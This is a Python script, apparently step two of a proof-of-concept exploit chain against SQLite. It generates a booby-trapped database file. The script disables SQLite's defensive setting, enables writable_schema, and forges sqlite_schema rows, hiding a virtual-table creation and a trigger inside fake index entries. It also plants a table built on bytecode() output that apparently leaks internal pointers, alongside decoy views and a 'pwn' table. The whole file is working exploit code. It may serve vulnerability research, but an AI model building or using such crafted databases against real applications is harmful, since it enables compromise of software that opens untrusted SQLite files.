#!/usr/bin/env python3
"""Step 2: trigger querying an FTS5 vtab (vacuum_db vs temp) created by a forged index row.
Usage: gen_step2.py <mode: vac|temp> <out.db>"""
import os, sqlite3, subprocess, sys

SQLITE = "/tmp/dyn-payload/sqlite3_354"
mode = sys.argv[1] if len(sys.argv) > 1 else "vac"
DB = sys.argv[2] if len(sys.argv) > 2 else "/tmp/dyn-payload/s2_%s.db" % mode


def run(db, sql):
    p = subprocess.run([SQLITE, db], input=sql, text=True, capture_output=True)
    if p.returncode != 0:
        sys.exit("sqlite3 failed: %s\n%s\n%s" % (p.returncode, p.stderr, p.stdout))


if os.path.exists(DB):
    os.remove(DB)
main_sql = """CREATE VIRTUAL TABLE ft USING fts5(a);
INSERT INTO ft(a) VALUES('hello world');
CREATE TABLE src(x);
INSERT INTO src VALUES(1);
CREATE VIEW lp AS SELECT 'decoy_lp' AS v;
CREATE VIEW pwn AS SELECT 'decoy_pwn' AS z;
"""
if mode == "vac":
    # decoy views in main for the vtab shadow tables created in vacuum_db
    main_sql += """CREATE VIEW v_data AS SELECT 1 AS id, zeroblob(0) AS block WHERE 0;
CREATE VIEW v_idx AS SELECT 1 AS segid, 2 AS term, 3 AS pgno WHERE 0;
CREATE VIEW v_content AS SELECT 1 AS id, 'x' AS c0 WHERE 0;
CREATE VIEW v_docsize AS SELECT 1 AS id, zeroblob(0) AS sz WHERE 0;
CREATE VIEW v_config AS SELECT 1 AS k, 2 AS v WHERE 0;
"""
run(DB, main_sql)
vtab_sql = "CREATE VIRTUAL TABLE %sv USING fts5(c0, content='')" % ("" if mode == "vac" else "temp.")
vq = "v('a*')" if mode == "vac" else "temp.v('a*')"
trig = ("CREATE TRIGGER tr AFTER INSERT ON src BEGIN "
        "INSERT INTO pwn SELECT 'trig:'||count(*) FROM %s; "
        "INSERT INTO pwn SELECT v FROM lp; END" % vq)
trap = [".dbconfig defensive off", "PRAGMA writable_schema=ON;",
        "INSERT INTO sqlite_schema(type,name,tbl_name,rootpage,sql) VALUES('table','lp','lp',2,"
        "'CREATE TABLE IF NOT EXISTS lp AS SELECT p4 AS v FROM bytecode(''SELECT rowid FROM ft'') WHERE opcode=''VOpen''');",
        "INSERT INTO sqlite_schema(type,name,tbl_name,rootpage,sql) VALUES('table','pwn','pwn',3,"
        "'CREATE TABLE IF NOT EXISTS pwn(z)');"]
esc = lambda s: s.replace("'", "''")
trap.append("INSERT INTO sqlite_schema(type,name,tbl_name,rootpage,sql) VALUES('index','vcreate','v',0,'%s');" % esc(vtab_sql))
trap.append("INSERT INTO sqlite_schema(type,name,tbl_name,rootpage,sql) VALUES('index','tr','src',0,'%s');" % esc(trig))
trap.append("PRAGMA writable_schema=RESET;")
run(DB, "\n".join(trap) + "\n")
print("built", DB, "mode", mode)
